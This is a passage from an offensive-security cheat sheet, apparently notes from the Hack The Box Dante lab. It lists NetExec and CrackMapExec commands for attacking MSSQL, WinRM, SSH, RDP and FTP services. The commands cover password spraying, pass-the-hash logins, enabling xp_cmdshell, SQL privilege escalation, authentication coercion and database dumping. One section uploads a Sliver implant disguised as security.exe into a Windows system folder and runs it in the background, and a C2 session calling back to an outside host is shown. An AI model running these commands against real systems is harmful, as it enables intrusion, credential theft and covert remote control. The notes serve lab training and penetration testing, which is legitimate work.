MSSQL       172.16.1.5      1433   DANTE-SQL01      [+] sophie:thisisagoodpassword(Pwn3d!)
MSSQL       172.16.1.5      1433   DANTE-SQL01      [+] Executed command via mssqlexec
MSSQL       172.16.1.5      1433   DANTE-SQL01      nt service\mssql$sqlexpress
```

* kick off a sliver implant in the background&#x20;

```
./nxc mssql 172.16.1.5 -u sophie -p thisisagoodpassword -X 'cmd.exe /c start /b C:\Windows\System32\spool\drivers\color\security.exe' --local-auth
[*] Session b00d3dc6 dante-dc01 - 10.10.14.3:33086 (DANTE-SQL01) - windows/amd64 - Sun, 19 May 2024 13:48:24 EDT
```

* dump accessible SQL Server data with `mssql_dumper`

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' -M mssql_dumper
```

* enumerate SQL privileges, escalate them, and roll back the change with `mssql_priv`

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' -M mssql_priv -o ACTION=enum_priv
nxc mssql TARGET -u USER -p 'PASSWORD' -M mssql_priv -o ACTION=privesc
nxc mssql TARGET -u USER -p 'PASSWORD' -M mssql_priv -o ACTION=rollback
```

* enable `xp_cmdshell` with `enable_cmdshell` when the login has permission

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' -M enable_cmdshell -o ACTION=enable
```

* use `mssql_coerce` to make SQL Server authenticate to a listener

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' -M mssql_coerce -o LISTENER=LISTENER_IP
```

### Authentication and database queries

```bash
nxc mssql -L
nxc mssql -M mssql_priv --options
```

* check domain or local SQL logins, including paired user and password files

```bash
nxc mssql TARGET -d DOMAIN -u USER -p 'PASSWORD'
nxc mssql TARGET -u USER -p 'PASSWORD' --local-auth
nxc mssql TARGET -u users.txt -p passwords.txt --no-bruteforce --continue-on-success
```

* list database names, then tables in a database, then rows in a table

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' -q 'SELECT name FROM master.dbo.sysdatabases'
nxc mssql TARGET -u USER -p 'PASSWORD' -q 'SELECT table_name FROM core_app.INFORMATION_SCHEMA.TABLES'
nxc mssql TARGET -u USER -p 'PASSWORD' -q 'SELECT * FROM [core_app].[dbo].tbl_users'
nxc mssql TARGET -u USER -p 'PASSWORD' -q 'SELECT * FROM [core_app].[dbo].tbl_flag'
nxc mssql TARGET -u USER -p 'PASSWORD' -q 'SELECT * FROM interns.dbo.details'
```

* run a Windows command through SQL Server, or use a cached Kerberos ticket

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' -x whoami
nxc mssql SQL_FQDN -u USER -k --use-kcache -q 'SELECT name FROM master.dbo.sysdatabases'
```

### Download File

Download a file through SQL Server:

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' --get-file C:/Windows/System32/drivers/etc/hosts hosts
```

### Upload File

```bash
./nxc mssql 172.16.1.5 -u sophie -p thisisapassword --put-file /home/ubuntu/Documents/htb/dante/security.exe 'C:\Windows\System32\spool\drivers\color\security.exe' --local-auth
```

### Local SQL login combinations

* query tables or execute a Windows command with a local SQL login

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' --local-auth -q 'SELECT * FROM interns.dbo.details'
nxc mssql TARGET -u USER -p 'PASSWORD' --local-auth -x whoami
```

* download a file or run SQL modules with local authentication

```bash
nxc mssql TARGET -u USER -p 'PASSWORD' --local-auth --get-file C:/Windows/System32/drivers/etc/hosts hosts
nxc mssql TARGET -u USER -p 'PASSWORD' --local-auth -M mssql_dumper
nxc mssql TARGET -u USER -p 'PASSWORD' --local-auth -M enable_cmdshell -o ACTION=enable
```

## WINRM

* attempt winrm authentication to multiple hosts with one set of credentials&#x20;

```
./nxc winrm targets.txt -u balthazar -p 'abc123!!!'
# domain authentication
./nxc winrm targets.txt -u 'HTB.local\balthazar' -p 'abc123!!!'
./nxc winrm targets.txt -u 'HTB.local\james' -p password123
```

* attempt winrm authentication to a domain with a username and hash

```
./nxc winrm targets.txt -d HTB.local -u blake -H 12f18eteb6f8187fa52f3f729896bbb7
./nxc winrm targets.txt -u Administrator -H b99ed3c3d34c4576bcd33c76420be934
```

* winrm with a single username and a password wordlist

```
./nxc winrm 172.16.1.101 -u dan.hard -p 172.16.1.101/passwordlist.txt
```

### Spraying and command execution

* pair users and passwords or keep checking after a successful login

```bash
nxc winrm TARGET -u users.txt -p passwords.txt --no-bruteforce --continue-on-success
```

* run a command with a password or a local account NT hash; `-X` runs PowerShell

```bash
nxc winrm TARGET -u USER -p 'PASSWORD' -x whoami
nxc winrm TARGET -u Administrator -H NT_HASH --local-auth -x whoami
nxc winrm TARGET -u USER -p 'PASSWORD' -X '$PSVersionTable'
```

## SSH

* attempt ssh authentication to multiple hosts with one set of credentials&#x20;

```
./nxc ssh targets.txt -u james -p password123
./nxc ssh targets.txt -u balthazar -p 'password123'
./nxc ssh targets.txt -u root -p asdfghjkl
```

* attempt ssh auth to any host in a subnet with one set of credentials&#x20;

```
./nxc ssh 172.16.1.0/24 -u james -p password123
```

* attempt ssh authentication with a keyfile instead of a password

```
./nxc ssh 172.16.1.0/24 -u root --key-file ./10.10.110.100/ssh/id_rsa -p ''
```

### Command execution

Run a command with a password or private key:

```bash
nxc ssh TARGET -u USER -p 'PASSWORD' -x id
nxc ssh TARGET -u USER --key-file id_ed25519 -p '' -x whoami
```

## RDP

* check credentials, including local accounts

```bash
nxc rdp TARGET -u USER -p 'PASSWORD'
nxc rdp TARGET -u USER -p 'PASSWORD' --local-auth
```

* capture the login prompt when NLA is disabled, or capture an authenticated session

```bash
nxc rdp TARGET --nla-screenshot
nxc rdp TARGET -u USER -p 'PASSWORD' --screenshot --screentime 5 --res 1280x720
```

## FTP

Test FTP authentication with NetExec:

```bash
nxc ftp TARGET -u USER -p 'PASSWORD'
```

## CrackMapExec database

`cmedb` opens the interactive CME 5.4 database shell. Its commands work inside that shell.

* create, list, and switch workspaces; open the SMB or MSSQL database

```text
cmedb
workspace create NAME
workspace list
workspace NAME
proto smb
proto mssql
back
```

* inspect credentials, hosts, and shares; add or remove a credential

```text
creds
creds USER
creds hash
creds plaintext
hosts
hosts HOST
shares
creds add DOMAIN USER PASSWORD
creds remove ID
```

* import Empire credentials or export database records

```text
import empire
export creds detailed creds.csv
export shares detailed shares.csv
export local_admins detailed local_admins.csv
export creds
exit
```

## Related tools

### Pcredz — Extract Credentials from PCAPs

```bash
# Docker
docker build -t pcredz .
docker run --rm -v $(pwd):/data pcredz -f capture.pcapng

# Direct
python3 Pcredz -t -v -f /path/to/capture.pcapng
```
